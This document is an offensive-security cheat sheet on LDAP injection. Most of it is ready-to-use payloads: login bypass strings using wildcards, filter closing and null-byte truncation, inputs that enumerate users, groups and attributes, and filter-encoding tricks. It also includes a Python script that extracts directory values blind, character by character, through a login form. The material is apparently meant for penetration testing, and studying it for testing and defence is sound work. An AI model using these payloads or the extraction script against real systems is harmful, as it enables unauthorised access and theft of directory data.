# LDAP Injection

## Overview

LDAP injection occurs when user input is inserted into LDAP queries without sanitization. Attackers can modify the query logic to bypass authentication, extract directory data, or enumerate users and groups.

## LDAP Query Syntax

### Basic Filter Structure

```
(attribute=value)           # Equality
(attribute=val*)            # Substring (starts with)
(attribute=*val)            # Substring (ends with)
(attribute=*val*)           # Substring (contains)
(attribute=*)               # Presence (attribute exists)
(attribute>=value)          # Greater or equal
(attribute<=value)          # Less or equal
(attribute~=value)          # Approximate match
```

### Logical Operators (Prefix Notation)

```
(&(filter1)(filter2))       # AND
(|(filter1)(filter2))       # OR
(!(filter))                 # NOT

# Example: find user "admin" with valid password
(&(uid=admin)(userPassword=secret))

# Example: find anyone in engineering or sales
(|(department=engineering)(department=sales))
```

## Authentication Bypass

### Basic Bypass

```
# Original query: (&(uid=INPUT)(userPassword=INPUT))

# Bypass by closing the filter early and adding always-true condition
Username: admin)(&)
Password: anything

# Result: (&(uid=admin)(&))(userPassword=anything))
# The (&) is always true; extra characters after first ) are ignored by some parsers

# Alternative bypass
Username: admin)(|(uid=*
Password: anything

# Result: (&(uid=admin)(|(uid=*))(userPassword=anything))
```

### Wildcard Bypass

```
# Using wildcards
Username: *
Password: *

# Result: (&(uid=*)(userPassword=*))
# Matches any user with any password attribute

# Partial wildcard
Username: adm*
Password: *
```

### Always-True Injection

```
# Inject OR with always-true
Username: *)(uid=*))(|(uid=*
Password: anything

# Or simply
Username: *))%00
Password: anything

# Null byte truncation (some implementations)
Username: admin)%00
Password: anything
# Query becomes: (&(uid=admin)\0)(userPassword=anything))
# Null byte truncates, effectively: (&(uid=admin))
```

### Comment/Truncation

```
# Some LDAP implementations support null byte truncation
admin)(&))%00
admin)\0
*)\0
```

## Data Extraction

### Attribute Enumeration

```
# Test for attribute existence using AND
Username: admin)(objectClass=*
# If login succeeds, the attribute exists

# Enumerate specific attributes
admin)(mail=*
admin)(telephoneNumber=*
admin)(description=*
admin)(memberOf=*
```

### Blind Data Extraction

Extract data character by character using wildcards:

```
# Extract the description field for admin
admin)(description=a*        -> test if description starts with 'a'
admin)(description=b*        -> test if description starts with 'b'
...
admin)(description=s*        -> success! starts with 's'
admin)(description=se*       -> test 'se'
admin)(description=sec*      -> test 'sec'
...
admin)(description=secret*   -> full value extracted
```

```python
# Automated extraction script
import requests
import string

extracted = ""
charset = string.ascii_lowercase + string.digits + string.punctuation

while True:
    found = False
    for c in charset:
        payload = f"admin)(description={extracted}{c}*"
        r = requests.post(url, data={"username": payload, "password": "*"})
        if "Welcome" in r.text:
            extracted += c
            found = True
            break
    if not found:
        break
print(f"Extracted: {extracted}")
```

### User Enumeration

```
# Enumerate valid usernames using OR
*)(uid=admin
*)(uid=root
*)(uid=test
*)(uid=guest
*)(uid=operator

# Wildcard enumeration
*)(uid=a*         -> users starting with 'a'
*)(uid=ad*        -> users starting with 'ad'
*)(uid=adm*       -> users starting with 'adm'
```

### Group Enumeration

```
# Find groups
*)(objectClass=groupOfNames
*)(objectClass=posixGroup
*)(cn=admin*

# Find group members
*)(memberOf=cn=admins,ou=groups,dc=target,dc=com
```

## Common LDAP Attributes

```
uid             # User ID / username
cn              # Common name
sn              # Surname
givenName       # First name
mail            # Email address
userPassword    # Password (hashed)
telephoneNumber # Phone number
description     # Description field
memberOf        # Group membership
objectClass     # Object type
ou              # Organizational unit
dc              # Domain component
dn              # Distinguished name
manager         # Manager DN
title           # Job title
department      # Department
homeDirectory   # Home directory path
loginShell      # Login shell
```

## Common LDAP Object Classes

```
person
organizationalPerson
inetOrgPerson
posixAccount
posixGroup
groupOfNames
top
account
```

## Injection in Different Contexts

### Search Filter Injection

```
# Original: (&(uid=INPUT)(objectClass=person))

# Enumerate all users
Input: *)(objectClass=*
# Result: (&(uid=*)(objectClass=*))(objectClass=person))

# Get specific attributes
Input: *)(mail=*
# Result: (&(uid=*)(mail=*))(objectClass=person))
```

### DN (Distinguished Name) Injection

```
# If user input goes into a DN
# Original: uid=INPUT,ou=users,dc=target,dc=com

# Inject additional components
Input: admin,ou=users,dc=target,dc=com\0
# Null byte may truncate the rest
```

### Attribute Value Injection

```
# If modifying LDAP entries
# Original: (description=INPUT)

# Inject to add attributes
Input: value)(uid=admin
```

## LDAP Injection in Web Applications

### Login Forms

```
# Test each field independently
# Username field:
*)(&
*))%00
admin)(&)
admin)(|(password=*))

# Password field:
*)(&
*))%00
```

### Search Functionality

```
# User search forms
# Original query: (cn=*INPUT*)

# Inject to expand search
Input: *)(objectClass=*
# Result: (cn=**)(objectClass=**)
```

## Blind LDAP Injection Detection

### Boolean-Based

```
# True condition (normal response)
admin)(objectClass=*

# False condition (error/different response)
admin)(objectClass=doesNotExist

# Compare response sizes/content to determine true vs false
```

### Error-Based

```
# Malformed queries may produce error messages
admin)(((
admin)))))
admin)%00%00
```

## Filter Bypass Techniques

### Encoding

```
# URL encoding
%28 = (
%29 = )
%26 = &
%7c = |
%21 = !
%2a = *
%00 = null

# Unicode/UTF-8 encoding
# Some LDAP servers process unicode differently
```

### Nested Filters

```
# Complex nested injection
admin)(|(objectClass=*)(&(uid=*)(objectClass=person
```

## Common Vulnerable Technologies

- Java LDAP (javax.naming.directory)
- PHP LDAP (ldap_search, ldap_bind)
- Python python-ldap
- .NET System.DirectoryServices
- Active Directory (via LDAP)
- OpenLDAP
- Apache Directory Server

## Detection Methodology

1. Identify LDAP-backed functionality (login, user search, directory browsing)
2. Test special characters: `*`, `(`, `)`, `\`, `&`, `|`, `!`
3. Inject wildcard `*` in username and password fields
4. Test authentication bypass payloads
5. Attempt boolean-based extraction if blind
6. Enumerate attributes and users using wildcards
7. Check error messages for LDAP query structure hints

## Tools

- **ldapsearch**: Command-line LDAP client for testing
- **Burp Suite**: Intruder with LDAP injection payload lists
- **LDAP Injection Scanner** (custom scripts): Automated testing
- **Apache Directory Studio**: LDAP browser for understanding directory structure
- **Nmap**: `ldap-search` NSE script for enumeration
